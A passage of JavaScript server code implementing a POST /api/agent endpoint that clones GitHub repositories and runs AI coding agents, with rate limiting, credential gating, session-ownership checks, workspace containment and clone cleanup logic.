    if (cause?.recoveryPath) error.recoveryPath = cause.recoveryPath;
    throw error;
  }
}

/** Logs a bounded internal locator only when the retained quarantine still exists. */
export async function reportScheduledCloneCleanupFailure(error, log = console.error) {
  const rawCode = typeof error?.code === 'string' ? error.code : '';
  const code = /^[A-Z0-9_]{1,64}$/.test(rawCode) ? rawCode : 'CLONE_CLEANUP_FAILED';
  let cleanupLocator;
  const recoveryPath = typeof error?.recoveryPath === 'string' && error.recoveryPath.length <= 4096
    ? error.recoveryPath
    : null;
  if (recoveryPath && path.basename(recoveryPath) === 'clone') {
    const candidate = path.basename(path.dirname(recoveryPath));
    if (/^\.nassaj-clone-cleanup-[a-zA-Z0-9]{6}$/.test(candidate)) {
      try {
        const stat = await fs.lstat(recoveryPath);
        if (stat.isDirectory() && !stat.isSymbolicLink()) cleanupLocator = candidate;
      } catch {
        cleanupLocator = undefined;
      }
    }
  }
  log('[agent] scheduled clone cleanup failed', {
    code,
    ...(cleanupLocator ? { cleanupLocator } : {}),
  });
}

/** Applies the caller's retention choice only to a server-created clone. */
export async function applyCloneRetentionPolicy(
  receipt,
  { cleanup, sessionId = null },
  dependencies = {},
) {
  if (!receipt) return 'not_created';
  if (!cleanup) {
    await retireServerCloneReceipt(receipt);
    return 'retained';
  }
  await cleanupClonedProject(receipt, sessionId, dependencies);
  return 'removed';
}


// ===============================
// External API Endpoint
// ===============================

/**
 * POST /api/agent
 *
 * Trigger an AI agent to work on a project.
 * Supports automatic GitHub branch and pull request creation after successful completion.
 *
 * ================================================================================================
 * REQUEST BODY PARAMETERS
 * ================================================================================================
 *
 * @param {string} githubUrl - (Conditionally Required) GitHub repository URL to clone.
 *                             Supported formats:
 *                             - HTTPS: https://github.com/owner/repo
 *                             - HTTPS with .git: https://github.com/owner/repo.git
 *                             - SSH: git@github.com:owner/repo
 *                             - SSH with .git: git@github.com:owner/repo.git
 *
 * @param {string} projectPath - (Conditionally Required) Path to existing project OR destination for cloning.
 *                               Behavior depends on usage:
 *                               - If used alone: Must point to existing project directory
 *                               - If used with githubUrl: Target location for cloning
 *                               - If omitted with githubUrl: Auto-generates temporary path in ~/.claude/external-projects/
 *
 * @param {string} message - (Required) Task description for the AI agent. Used as:
 *                          - Instructions for the agent
 *                          - Source for auto-generated branch names (if createBranch=true and no branchName)
 *                          - Fallback for PR title if no commits are made
 *
 * @param {string} credentialId - (Optional) The credential the run uses (ADR-273). A continued session keeps
 *                        its own: another id is refused with 409 CREDENTIAL_PIN_MISMATCH.
 *
 * @param {string} provider - (Optional) AI provider to use. Options: 'claude' | 'codex' | 'opencode' | 'glm'
 *                           Default: the node default harness (ADR-258 D7) when this API can run it,
 *                           else the first enabled harness it can run. A harness the owner turned
 *                           off answers 409 `harness_disabled`; an unreadable setting 503
 *                           `harness_availability_unavailable`; both before any clone or writer.
 *
 * @param {boolean} stream - (Optional) Enable Server-Sent Events (SSE) streaming for real-time updates.
 *                          Default: true
 *                          - true: Returns text/event-stream with incremental updates
 *                          - false: Returns complete JSON response after completion
 *
 * @param {string} model - (Optional) Model identifier for providers.
 *
 *                        Claude models: 'sonnet' (default), 'opus', 'haiku', 'opusplan', 'sonnet[1m]'
 *                        Codex models: 'gpt-5.2' (default), 'gpt-5.1-codex-max', 'o3', 'o4-mini'
 *
 * @param {boolean} cleanup - (Optional) Auto-cleanup project directory after completion.
 *                           Default: true
 *                           Behavior:
 *                           - Only applies when cloning via githubUrl (not for existing projectPath)
 *                           - Deletes cloned repository after 5 seconds
 *                           - Also deletes associated Claude session directory
 *                           - Remote branch and PR remain on GitHub if created
 *
 * @param {string} githubToken - (Optional) GitHub Personal Access Token for authentication.
 *                              Overrides stored token from user settings.
 *                              Required for:
 *                              - Private repositories
 *                              - Branch/PR creation features
 *                              Token must have 'repo' scope for full functionality.
 *
 * @param {string} branchName - (Optional) Custom name for the Git branch.
 *                             If provided, createBranch is automatically set to true.
 *                             Validation rules (errors returned if violated):
 *                             - Cannot be empty or whitespace only
 *                             - Cannot start or end with dot (.)
 *                             - Cannot contain consecutive dots (..)
 *                             - Cannot contain spaces
 *                             - Cannot contain special characters: ~ ^ : ? * [ \
 *                             - Cannot contain @{
 *                             - Cannot start or end with forward slash (/)
 *                             - Cannot contain consecutive slashes (//)
 *                             - Cannot end with .lock
 *                             - Cannot contain ASCII control characters
 *                             Examples: 'feature/user-auth', 'bugfix/login-error', 'refactor/db-optimization'
 *
 * @param {boolean} createBranch - (Optional) Create a new Git branch after successful agent completion.
 *                                Default: false (or true if branchName is provided)
 *                                Behavior:
 *                                - Creates branch locally and pushes to remote
 *                                - If branch exists locally: Checks out existing branch (no error)
 *                                - If branch exists on remote: Uses existing branch (no error)
 *                                - Branch name: Custom (if branchName provided) or auto-generated from message
 *                                - Requires either githubUrl OR projectPath with GitHub remote
 *
 * @param {boolean} createPR - (Optional) Create a GitHub Pull Request after successful completion.
 *                            Default: false
 *                            Behavior:
 *                            - PR title: First commit message (or fallback to message parameter)
 *                            - PR description: Auto-generated from all commit messages
 *                            - Base branch: Always 'main' (currently hardcoded)
 *                            - If PR already exists: GitHub returns error with details
 *                            - Requires either githubUrl OR projectPath with GitHub remote
 *
 * ================================================================================================
 * PATH HANDLING BEHAVIOR
 * ================================================================================================
 *
 * Scenario 1: Only githubUrl provided
 *   Input:  { githubUrl: "https://github.com/owner/repo" }
 *   Action: Clones to auto-generated temporary path: ~/.claude/external-projects/<hash>/
 *   Cleanup: Yes (if cleanup=true)
 *
 * Scenario 2: Only projectPath provided
 *   Input:  { projectPath: "/home/user/my-project" }
 *   Action: Uses existing project at specified path
 *   Validation: Path must exist and be accessible
 *   Cleanup: No (never cleanup existing projects)
 *
 * Scenario 3: Both githubUrl and projectPath provided
 *   Input:  { githubUrl: "https://github.com/owner/repo", projectPath: "/custom/path" }
 *   Action: Clones githubUrl to projectPath location
 *   Validation:
 *     - If projectPath exists with git repo:
 *       - Compares remote URL with githubUrl
 *       - If URLs match: Reuses existing repo
 *       - If URLs differ: Returns error
 *   Cleanup: Yes (if cleanup=true)
 *
 * ================================================================================================
 * GITHUB BRANCH/PR CREATION REQUIREMENTS
 * ================================================================================================
 *
 * For createBranch or createPR to work, one of the following must be true:
 *
 * Option A: githubUrl provided
 *   - Repository URL directly specified
 *   - Works with both cloning and existing paths
 *
 * Option B: projectPath with GitHub remote
 *   - Project must be a Git repository
 *   - Must have 'origin' remote configured
 *   - Remote URL must point to github.com
 *   - System auto-detects GitHub URL via: git remote get-url origin
 *
 * Additional Requirements:
 *   - Valid GitHub token (from settings or githubToken parameter)
 *   - Token must have 'repo' scope for private repos
 *   - Project must have commits (for PR creation)
 *
 * ================================================================================================
 * VALIDATION & ERROR HANDLING
 * ================================================================================================
 *
 * Input Validations (400 Bad Request):
 *   - Either githubUrl OR projectPath must be provided (not neither)
 *   - message must be non-empty string
 *   - provider must be 'claude', 'codex', 'opencode', or 'glm'
 *   - createBranch/createPR requires githubUrl OR projectPath (not neither)
 *   - branchName must pass Git naming rules (if provided)
 *
 * Availability (ADR-258): 409 `harness_disabled`, 503 `harness_availability_unavailable`.
 *
 * Runtime Validations (500 Internal Server Error or specific error in response):
 *   - projectPath must exist (if used alone)
 *   - GitHub URL format must be valid
 *   - Git remote URL must include github.com (for projectPath + branch/PR)
 *   - GitHub token must be available (for private repos and branch/PR)
 *   - Directory conflicts handled (existing path with different repo)
 *
 * Branch Name Validation Errors (returned in response, not HTTP error):
 *   Invalid names return: { branch: { error: "Invalid branch name: <reason>" } }
 *   Examples:
 *   - "my branch" → "Branch name cannot contain spaces"
 *   - ".feature" → "Branch name cannot start with a dot"
 *   - "feature.lock" → "Branch name cannot end with .lock"
 *
 * ================================================================================================
 * RESPONSE FORMATS
 * ================================================================================================
 *
 * Streaming Response (stream=true):
 *   Content-Type: text/event-stream
 *   Events:
 *     - { type: "status", message: "...", projectPath: "..." }
 *     - { type: "claude-response", data: {...} }
 *     - { type: "github-branch", branch: { name: "...", url: "..." } }
 *     - { type: "github-pr", pullRequest: { number: 42, url: "..." } }
 *     - { type: "github-error", error: "..." }
 *     - { type: "done" }
 *
 * Non-Streaming Response (stream=false):
 *   Content-Type: application/json
 *   {
 *     success: true,
 *     sessionId: "session-123",
 *     messages: [...],        // Assistant messages only (filtered)
 *     tokens: {
 *       inputTokens: 150,
 *       outputTokens: 50,
 *       cacheReadTokens: 0,
 *       cacheCreationTokens: 0,
 *       totalTokens: 200
 *     },
 *     projectPath: "/path/to/project",
 *     branch: {               // Only if createBranch=true
 *       name: "feature/xyz",
 *       url: "https://github.com/owner/repo/tree/feature/xyz"
 *     } | { error: "..." },
 *     pullRequest: {          // Only if createPR=true
 *       number: 42,
 *       url: "https://github.com/owner/repo/pull/42"
 *     } | { error: "..." }
 *   }
 *
 * Error Response:
 *   HTTP Status: 400, 401, 500
 *   Content-Type: application/json
 *   { success: false, error: "Error description" }
 *
 * ================================================================================================
 * EXAMPLES
 * ================================================================================================
 *
 * Example 1: Clone and process with auto-cleanup
 *   POST /api/agent
 *   { "githubUrl": "https://github.com/user/repo", "message": "Fix bug" }
 *
 * Example 2: Use existing project with custom branch and PR
 *   POST /api/agent
 *   {
 *     "projectPath": "/home/user/project",
 *     "message": "Add feature",
 *     "branchName": "feature/new-feature",
 *     "createPR": true
 *   }
 *
 * Example 3: Clone to specific path with auto-generated branch
 *   POST /api/agent
 *   {
 *     "githubUrl": "https://github.com/user/repo",
 *     "projectPath": "/tmp/work",
 *     "message": "Refactor code",
 *     "createBranch": true,
 *     "cleanup": false
 *   }
 */
// SEC-AGENT-RL: /api/agent is the most dangerous authenticated surface in the
// app — it runs an agent with permissionMode:'bypassPermissions' inside a
// workspace, spawns git subprocesses, and (with createPR) talks to the GitHub
// API. It had NO rate limit at all, so a single leaked API key could be used to
// fan out unbounded concurrent agent runs (CPU/RAM exhaustion of the whole box,
// plus provider-quota burn). Same in-memory per-IP limiter used on the auth
// endpoints (middleware/rate-limit.js). Deliberately generous — agent runs are
// long and legitimately bursty — but bounded.
const agentLimiter = createRateLimiter({
  windowMs: 60_000,
  max: 20,
  message: 'Too many agent requests, please try again later',
});

router.post(
  '/sse-ticket',
  agentLimiter,
  requireExternalApiEnabled,
  validateExternalApiHeader,
  (req, res) => {
    if (req.assertCurrentIdentity?.() !== true) {
      res.set('Cache-Control', 'no-store');
      return refuseApiKey(res, apiKeyPrincipalRefusal(req.user));
    }
    const minted = mintAgentSseTicket({
      userId: req.user.id,
      role: req.user.role,
      authorizationGeneration: req.user.authorizationGeneration,
      authenticationCredentialId: req.user.authenticationCredentialId,
      path: `${req.baseUrl}/`,
      method: 'POST',
    });
    res.setHeader('Cache-Control', 'no-store');
    res.status(201).json(minted);
  },
);

// ADR-102 (T-1242): `requireExternalApiEnabled` MUST precede
// `validateExternalApiKey` — the latter's IS_PLATFORM branch authenticates
// without a credential, so a gate behind it would not gate that path at all.
// The order is pinned by server/services/external-api-gate.test.ts.
/** The gate's input for a REST agent run (glm runs on the OpenCode carrier's `glm` entry). */
function agentCredentialTurn(actor, provider, model, sessionId, credentialId) {
  const rawModel = typeof model === 'string' && model.trim() ? model.trim() : null;
  const gateModel = provider === 'glm'
    ? (rawModel ? (rawModel.startsWith('glm/') ? rawModel : `glm/${rawModel}`) : null)
    : rawModel;
  return {
    actor,
    provider: provider === 'glm' ? 'opencode' : provider,
    mode: 'agent',
    model: gateModel,
    sessionId: typeof sessionId === 'string' ? sessionId : null,
    // ADR-273 §3.3: ignored while NASSAJ_MULTI_CREDENTIALS is off.
    requestedCredentialId: storedCredentialRequest(credentialId),
  };
}

/** The 409 body of a typed credential refusal, or null for any other error. */
function credentialRefusalBody(error) {
  const refusal = credentialTurnRefusalOf(error);
  return refusal && { error: refusal.message, code: refusal.code, credential: refusal.credential };
}

/**
 * ADR-152 A1 §3.5: the credential gate for a REST agent run. ADR-273 P1-L2: the
 * admission is what the launcher consumes. `refusal` is the 409 body when the
 * caller has no linked credential (own or granted), else null.
 * @param {unknown} actor
 * @param {string} provider
 * @param {unknown} model
 * @param {unknown} sessionId
 * @param {unknown} [credentialId] the credential the caller asked for
 * @returns {{ refusal: { error: string, code: string, credential: Record<string, unknown> } | null, admission: unknown }}
 */
export function admitAgentRunCredential(actor, provider, model, sessionId, credentialId) {
  const turn = agentCredentialTurn(actor, provider, model, sessionId, credentialId);
  try {
    const admission = admitCredentialTurn(turn);
    // T-1801 M5: a headless run audits its redaction warnings too (never throws).
    auditRunRedactionWarning({ userId: actor, provider, sessionId: turn.sessionId });
    return { refusal: null, admission };
  } catch (error) {
    const refusal = credentialRefusalBody(error);
    if (!refusal) throw error;
    return { refusal, admission: null };
  }
}

/**
 * The 409 body when the caller has no linked credential, else null.
 * @param {unknown} actor
 * @param {string} provider
 * @param {unknown} model
 * @param {unknown} sessionId
 * @returns {{ error: string, code: string, credential: Record<string, unknown> } | null}
 */
export function refuseUnlinkedAgentRun(actor, provider, model, sessionId) {
  return admitAgentRunCredential(actor, provider, model, sessionId).refusal;
}

/**
 * ADR-273 P1-L2: re-admits the run at its start point (after the clone and model
 * lookups) against its entry admission; the launcher options carry the result.
 * A refusal (the loss rule, a moved pin) throws; nothing is started.
 * @returns {Record<symbol, unknown>} the options fragment every launcher spreads
 */
function readmitAgentRunCredential(actor, provider, model, sessionId, credentialId, admitted) {
  if (!admitted) return {};
  const admission = admitCredentialTurn({ ...agentCredentialTurn(actor, provider, model, sessionId, credentialId), admitted });
  return admission ? { [CREDENTIAL_HANDLE]: admission } : {};
}

/** ADR-173 H5 409 bodies: the reason tells the caller which case refused him. */
const NOT_SESSION_OWNER_REFUSAL = Object.freeze({
  error: 'Only the member who started this conversation can continue it through the API; continue it from the chat.',
  code: 'shared_writing_unsupported',
  reason: 'not_session_owner',
});
const OWNER_UNCONFIRMED_REFUSAL = Object.freeze({
  error: 'This conversation has no confirmed owner, so it cannot be continued through the API; continue it from the chat.',
  code: 'shared_writing_unsupported',
  reason: 'owner_unconfirmed',
});

/**
 * ADR-173 rev.3 H5 (always on, no flag): the refusal for a REST resume of
 * `sessionId` by `userId`, or null when the resume may proceed. Seeing a session
 * is not writing it; and shared writing (a writer who is not the strict spawn
 * owner, including a session with no determinable owner) is chat-only in v1.
 * @param {unknown} sessionId
 * @param {number|null} userId
 * @returns {{ status: number, body: { error: string, code?: string, reason?: string } } | null}
 */
export function refuseAgentSessionResume(sessionId, userId) {
  if (!sessionId) return null;
  if (typeof sessionId !== 'string' || !isSessionVisibleToUser(sessionId, userId)) {
    return { status: 404, body: { error: 'Session not found' } };
  }
  if (!isSessionWritableByUser(sessionId, userId)) {
    return { status: 403, body: { error: 'This session is not writable by you.', code: 'SESSION_WRITE_FORBIDDEN' } };
  }
  const strictOwner = participantsDb.resolveStrictSpawnOwnerUserId(sessionId);
  if (strictOwner !== userId) {
    return { status: 409, body: strictOwner === null ? OWNER_UNCONFIRMED_REFUSAL : NOT_SESSION_OWNER_REFUSAL };
  }
  return null;
}

/**
 * ADR-282: the project gate of an API-key run, a clone target and the registration that makes the
 * caller its creator. Sends the refusal and returns true when the caller may not start work there.
 */
function refuseRunFolder(req, res, folder) {
  const userId = req.user?.id ?? null;
  if (isProjectPathWritableByUser(folder, userId)) return false;
  const refusal = projectWriteRefusal(folder, userId);
  res.status(refusal.code ? 403 : 404).json(refusal);
  return true;
}

/** The harnesses this REST surface can run (glm rides the OpenCode carrier). */
const AGENT_API_PROVIDERS = Object.freeze(['claude', 'codex', 'opencode', 'glm']);

/** ADR-258 C4: the 409/503 answer of an availability refusal (nothing was started). */
function sendAvailabilityRefusal(res, refusal) {
  if (refusal.code === HARNESS_NOT_READY_ON_WINDOWS_CODE) {
    return res.status(409).json({ error: HARNESS_NOT_READY_ON_WINDOWS_MESSAGE, code: refusal.code, notStarted: true });
  }
  const disabled = refusal.code === 'harness_disabled';
  return res.status(disabled ? 409 : 503).json({
    error: disabled ? 'This harness is turned off on this node.' : 'Harness availability cannot be read right now.',
    code: refusal.code,
    notStarted: true,
  });
}

/**
 * The desktop edition updates only while nothing runs (ADR-276 D8), so it counts a run from its
 * first step to its last, also when the client leaves. Other editions wait for its session as before.
 */
function countedAsTurn(run) {
  return async (req, res) => {
    if (!desktopProfileActive()) return run(req, res);
    let lease;
    try {
      lease = await acquireApplicationWriterLease('provider-turn');
    } catch (error) {
      const { gateDenial, code } = reportWriterLeaseRefusal('Agent run rejected: writer lease', error);
      const message = gateDenial ? 'Nassaj is closing for an update.' : 'The run could not start.';
      return res.status(gateDenial ? 409 : 500).json({ error: message, code, notStarted: true });
    }
    try {
      return await run(req, res);
    } finally {
      lease.release();
    }
  };
}

router.post('/', agentLimiter, requireExternalApiEnabled, validateExternalApiKey, parseAuthenticatedBody, countedAsTurn(async (req, res) => {
  const { githubUrl, projectPath, message, model, effort, githubToken, branchName, sessionId } = req.body;

  // Parse stream and cleanup as booleans (handle string "true"/"false" from curl)
  const stream = req.body.stream === undefined ? true : (req.body.stream === true || req.body.stream === 'true');
  const cleanup = req.body.cleanup === undefined ? true : (req.body.cleanup === true || req.body.cleanup === 'true');

  // If branchName is provided, automatically enable createBranch
  const createBranch = branchName ? true : (req.body.createBranch === true || req.body.createBranch === 'true');
  const createPR = req.body.createPR === true || req.body.createPR === 'true';
  let workspaceFence = null;

  // Validate inputs
  if (!githubUrl && !projectPath) {
    return res.status(400).json({ error: 'Either githubUrl or projectPath is required' });
  }

  if (typeof message !== 'string' || !message.trim()) {
    return res.status(400).json({ error: 'message is required' });
  }

  // GL-8 (ADR-062): glm joins the allowlist for the AGENT surface — the
  // /api/agent endpoint is inherently an agent run (never chat), so glm maps to
  // the OpenCode carrier (flag-gated, enforced in the dispatch below).
  //
  // T-1953/ADR-229: retired bodies (cursor, kimi, qwen, hermes) get the same
  // typed refusal as the sockets, before any writer, clone or project registration.
  if (isRetiredProvider(req.body.provider)) {
    return res.status(400).json({ error: PROVIDER_REMOVED_MESSAGE, code: PROVIDER_REMOVED_CODE });
  }
  // ADR-258 C4: the owner's harness switch, before any writer, clone or registration.
  const resolvedProvider = resolveRequestedHarness(req.body.provider, AGENT_API_PROVIDERS);
  if ('refusal' in resolvedProvider) return sendAvailabilityRefusal(res, resolvedProvider.refusal);
  const { provider } = resolvedProvider;
  if (!AGENT_API_PROVIDERS.includes(provider)) {
    return res.status(400).json({ error: 'provider must be "claude", "codex", "opencode", or "glm"' });
  }

  // GL-8 (ADR-062): the GLM agent surface rides ENTIRELY on the OpenCode carrier,
  // which is gated behind the NASSAJ_OPENCODE_CARRIER fleet flag (default OFF). With
  // the flag OFF there is no available agent path for glm (its toolless chat surface
  // is separate and unaffected), so refuse here — a pre-flight refusal BEFORE any
  // writer/SSE headers or project registration, mirroring the WS dispatch where a
  // flag-OFF glm agent turn is never routed to the carrier. Flag OFF ⇒ exact prior
  // behavior (glm was not an allowed agent provider at all).
  if (provider === 'glm' && !isOpenCodeCarrierEnabled()) {
    return res.status(400).json({ error: 'glm agent provider is not enabled' });
  }

  // ADR-152 A1 §3.5 (AT1): a member with no credential and no usable grant is
  // refused before any clone, registration or writer — nothing starts.
  let credentialRefusal;
  let admittedCredential;
  try {
    ({ refusal: credentialRefusal, admission: admittedCredential } = admitAgentRunCredential(
      req.user?.id, provider, model, sessionId, req.body.credentialId,
    ));
  } catch (error) {
    console.error('[agent] credential gate failed', { code: error?.code ?? null });
    return res.status(error?.statusCode ?? 500).json({
      error: 'This run needs a signed-in member.', code: error?.code ?? 'CREDENTIAL_GATE_FAILED',
    });
  }
  if (credentialRefusal) {
    return res.status(409).json(credentialRefusal);
  }

  // B-36: a client-supplied projectPath (existing project or clone target) must
  // resolve (symlinks included) inside WORKSPACES_ROOT — same containment gate
  // as project creation — so an API key cannot point the agent at arbitrary
  // host directories (e.g. /etc, another user's tree).
  if (projectPath) {
    const workspaceValidation = await validateWorkspacePath(projectPath);
    assertAgentAccessCurrent(req, null, true);
    if (!workspaceValidation.valid) {
      return res.status(400).json({ error: workspaceValidation.error });
    }
    // B-1373: never run an agent over (or register) the service user's home.
    if (isForbiddenProjectRoot(workspaceValidation.resolvedPath || projectPath)) {
      return res.status(400).json({ error: 'Project root is not allowed', code: 'PROJECT_ROOT_FORBIDDEN' });
    }
    // Shared launch gate: only people added to the project run in its folder, or around it.
    if (refuseRunFolder(req, res, projectPath)) return;
    if (isProjectMembershipEnforced()) {
      workspaceFence = captureWorkspaceTopologyFence(projectPath, req.user?.id ?? null, {
        sessionId: typeof sessionId === 'string' ? sessionId : null,
        consent: 'control',
      });
      if (!workspaceFence) return res.status(404).json({ error: 'Project not found' });
    }
  }

  const resumeRefusal = refuseAgentSessionResume(sessionId, req.user?.id ?? null);
  if (resumeRefusal) {
    return res.status(resumeRefusal.status).json(resumeRefusal.body);
  }

  // Validate GitHub branch/PR creation requirements
  // Allow branch/PR creation with projectPath as long as it has a GitHub remote
  if ((createBranch || createPR) && !githubUrl && !projectPath) {
    return res.status(400).json({ error: 'createBranch and createPR require either githubUrl or projectPath with a GitHub remote' });
  }

  let finalProjectPath = null;
  let cloneCreationReceipt = null;
  let writer = null;
  // SEC-SSE-ABORT state. `requestCompleted` distinguishes the normal end-of-run
  // 'close' (which Node also emits) from a PREMATURE client disconnect.
  let requestCompleted = false;
  let clientDisconnected = false;

  /**
   * Premature client disconnect handler.
   *
   * Before this, `POST /api/agent` had NO disconnect handling at all: when the
   * caller hung up mid-stream the agent run kept going — writing every chunk
   * into a dead socket, holding its entry in claude-sdk's `activeSessions`, and
   * therefore holding the deployment gate open (safe-restart counts live
   * sessions; ghost-detach is disabled and DRAIN_TIMEOUT_MS=0 in this install).
   * A handful of abandoned curl calls could pin restarts indefinitely.
   *
   * Now: writes are muted immediately and, for the claude provider, the run is
   * aborted through the EXPORTED `abortClaudeSDKSession` (claude-sdk.js is not
   * modified). Other providers own their own child-process lifetime; for them we
   * only mute the writer and log, which is still a strict improvement.
   */
  const handleClientDisconnect = () => {
    if (requestCompleted || clientDisconnected) {
      return;
    }
    clientDisconnected = true;

    if (writer && typeof writer.markClientGone === 'function') {
      writer.markClientGone();
    }

    const runSessionId = writer && typeof writer.getSessionId === 'function'
      ? writer.getSessionId()
      : null;

    if (provider !== 'claude' || !runSessionId) {
      console.warn(
        `[agent] client disconnected mid-run (provider=${provider}, `
        + `session=${runSessionId || 'none'}); output muted`
      );
      return;
    }

    if (!isClaudeSDKSessionActive(runSessionId)) {
      return;
    }

    console.warn(`[agent] client disconnected — aborting claude session ${runSessionId}`);
    Promise.resolve()
      .then(() => abortClaudeSDKSession(runSessionId))
      .catch((abortError) => {
        console.error('[agent] failed to abort session after client disconnect:', abortError?.message);
      });
  };

  req.on('close', handleClientDisconnect);
  req.on('aborted', handleClientDisconnect);

  try {
    // Determine the final project path
    if (githubUrl) {
      // Clone repository (to projectPath if provided, otherwise generate path)
      const tokenToUse = githubToken || githubTokensDb.getActiveGithubToken(req.user.id);

      let targetPath;
      if (projectPath) {
        targetPath = projectPath;
      } else {
        // Generate a unique path for cloning
        const repoHash = crypto.createHash('md5').update(githubUrl + Date.now()).digest('hex');
        targetPath = path.join(os.homedir(), '.claude', 'external-projects', repoHash);
      }

      if (isProjectMembershipEnforced() && !workspaceFence) {
        const targetValidation = await validateWorkspacePath(targetPath);
        assertAgentAccessCurrent(req, null, true);
        if (!targetValidation.valid) return res.status(400).json({ error: targetValidation.error });
        workspaceFence = captureWorkspaceTopologyFence(targetPath, req.user?.id ?? null);
        if (!workspaceFence) return res.status(404).json({ error: 'Project not found' });
      }
      assertAgentAccessCurrent(req, workspaceFence, true);
      // ADR-282: never clone into, or around, a project the caller was not added to.
      if (refuseRunFolder(req, res, targetPath)) return;

      const cloneResult = await cloneGitHubRepoWithReceipt(githubUrl.trim(), tokenToUse, targetPath);
      finalProjectPath = cloneResult.projectPath;
      cloneCreationReceipt = cloneResult.creationReceipt;
      assertAgentAccessCurrent(req, workspaceFence, false);

      // B-36 edge case: a githubUrl-only request generates its own clone path which
      // bypassed the validateWorkspacePath pre-flight above (only projectPath was
      // checked). Run the same containment gate on the post-clone path so the auto-
      // generated clone target also stays inside WORKSPACES_ROOT and is never a
      // system directory.
      const clonePathValidation = await validateWorkspacePath(finalProjectPath);
      assertAgentAccessCurrent(req, workspaceFence, false);
      if (!clonePathValidation.valid) {
        if (cloneCreationReceipt) {
          try {
            await applyCloneRetentionPolicy(cloneCreationReceipt, { cleanup });
          } catch (cleanupError) {
            return res.status(500).json({
              error: 'Created repository cleanup failed',
              code: cleanupError?.code ?? 'CLONE_CLEANUP_FAILED',
            });
          }
        }
        return res.status(400).json({ error: clonePathValidation.error });
      }
    } else {
      // Use existing project path
      finalProjectPath = normalizeProjectPath(path.resolve(projectPath));

      // Verify the path exists
      try {
        await fs.access(finalProjectPath);
        assertAgentAccessCurrent(req, workspaceFence, false);
      } catch (error) {
        if (error instanceof AgentAccessFenceError) throw error;
        throw new Error(`Project path does not exist: ${finalProjectPath}`);
      }
    }

    finalProjectPath = normalizeProjectPath(finalProjectPath);
    assertAgentAccessCurrent(req, workspaceFence, !githubUrl);
    // B-1373: refuse to register a protected root (home / credential location).
    if (isForbiddenProjectRoot(finalProjectPath)) {
      return res.status(400).json({ error: 'Project root is not allowed', code: 'PROJECT_ROOT_FORBIDDEN' });
    }

    // ADR-282: the folder is judged again right before the caller becomes its creator.
    if (refuseRunFolder(req, res, finalProjectPath)) return;

    // Register project path in DB (or reuse existing registration).
    // Attribute the creator so the private-project authorization layer (B-PRIV)
    // can identify the owner. Re-used rows keep their original created_by.
    // B-1096: launching or resuming a session must NOT un-archive the project —
    // preserveArchived keeps an archived row archived (restore is /restore-only);
    // an existing row (active or archived) returns as active_conflict.
    const creatorUserId = Number.isInteger(req.user?.id) ? req.user.id : null;
    const registrationResult = projectsDb.createProjectPath(finalProjectPath, null, creatorUserId, { preserveArchived: true });
    if (registrationResult.outcome === 'active_conflict') {
      console.log('Project registration already exists for:', finalProjectPath);
    } else {
      console.log('Project registered:', registrationResult.project);
    }

    const registeredProject = projectsDb.getProjectPath(finalProjectPath);
    if (!registeredProject?.project_id || !Number.isInteger(req.user?.id)) {
      return res.status(503).json({
        error: 'Permission launch context is unavailable.',
        code: 'PERMISSION_LAUNCH_CONTEXT_INVALID',
        notStarted: true,
      });
    }
    workspaceFence = isProjectMembershipEnforced()
      ? captureWorkspaceTopologyFence(finalProjectPath, req.user.id, {
          sessionId: typeof sessionId === 'string' ? sessionId : null,
          consent: 'control',
        })
      : null;
    if (isProjectMembershipEnforced() && !workspaceFence) {
      throw new AgentAccessFenceError('project_access_changed', true);
    }
    assertAgentAccessCurrent(req, workspaceFence, true);
    let permissionExecution;
    try {
      const authorizeProviderExecution = req.app?.locals?.authorizeProviderExecution;
      if (typeof authorizeProviderExecution !== 'function') {
        throw new Error('PERMISSION_AUTHORIZER_UNAVAILABLE');
      }
      const permission = authorizeProviderExecution(req.user, {
        launchId: crypto.randomUUID(),
        principalId: `user:${req.user.id}`,
        sessionId: typeof sessionId === 'string' && sessionId ? sessionId : null,
        projectId: registeredProject.project_id,
        workspacePath: finalProjectPath,
        provider,
        body: provider,
        engine: provider === 'claude' || provider === 'codex' ? 'sdk' : 'cli',
        entrypoint: 'rest.agent',
        purpose: provider === 'claude' || provider === 'codex' ? 'sdk_turn' : 'spawn',
      });
      if (permission.kind === 'denied') {
        return res.status(403).json({
          error: 'The requested permission profile is unavailable.',
          code: 'PERMISSION_DENIED',
          reasonCodes: permission.reasonCodes,
          notStarted: true,
        });
      }
      permissionExecution = permission.execution;
    } catch (error) {
      return sendAdmissionFailureResponse(res, {
        entrypoint: 'rest.agent',
        sessionId: typeof sessionId === 'string' && sessionId ? sessionId : null,
        userId: req.user?.id,
        provider,
        purpose: provider === 'claude' || provider === 'codex' ? 'sdk_turn' : 'spawn',
      }, error);
    }

    // Set up writer based on streaming mode
    if (stream) {
      assertAgentAccessCurrent(req, workspaceFence, true);
      // Set up SSE headers for streaming
      res.setHeader('Content-Type', 'text/event-stream');
      res.setHeader('Cache-Control', 'no-cache');
      res.setHeader('Connection', 'keep-alive');
      res.setHeader('X-Accel-Buffering', 'no'); // Disable nginx buffering

      writer = new SSEStreamWriter(res, req.user.id, req.user, () => {
        if (req.assertCurrentIdentity?.() !== true) return 'identity_changed';
        return workspaceFence && !isWorkspaceTopologyFenceCurrent(workspaceFence)
          ? 'project_access_changed' : null;
      });
      const registrationStale = writer.staleAccessCode();
      if (registrationStale) throw new AgentAccessFenceError(registrationStale, true);

      // Send initial status
      writer.send({
        type: 'status',
        message: githubUrl ? 'Repository cloned and session started' : 'Session started',
        projectPath: finalProjectPath
      });
    } else {
      // Non-streaming mode: collect messages
      writer = new ResponseCollector(req.user.id);

      // Collect initial status message
      writer.send({
        type: 'status',
        message: githubUrl ? 'Repository cloned and session started' : 'Session started',
        projectPath: finalProjectPath
      });
    }

    let providerModels;
    try {
      if (provider === 'codex' || provider === 'opencode') {
        assertAgentAccessCurrent(req, workspaceFence, true);
        providerModels = (await providerModelsService.getProviderModels(
          provider,
          { credential: admittedCredential },
          req.user?.id ?? null,
          req.user,
        )).models;
        assertAgentAccessCurrent(req, workspaceFence, false);
      }
    } catch (error) {
      try { permissionExecution.notStarted(); } catch { /* durable generation block is authoritative */ }
      throw error;
    }

    let credentialOption;
    try {
      credentialOption = readmitAgentRunCredential(
        req.user?.id, provider, model, sessionId, req.body.credentialId, admittedCredential,
      );
    } catch (error) {
      try { permissionExecution.notStarted(); } catch { /* durable generation block is authoritative */ }
      throw error;
    }

    // Start the appropriate session
    assertAgentAccessCurrent(req, workspaceFence, true);
    // The REST agent bypasses chat dispatch. Only the model-facing prompt needs escaping.
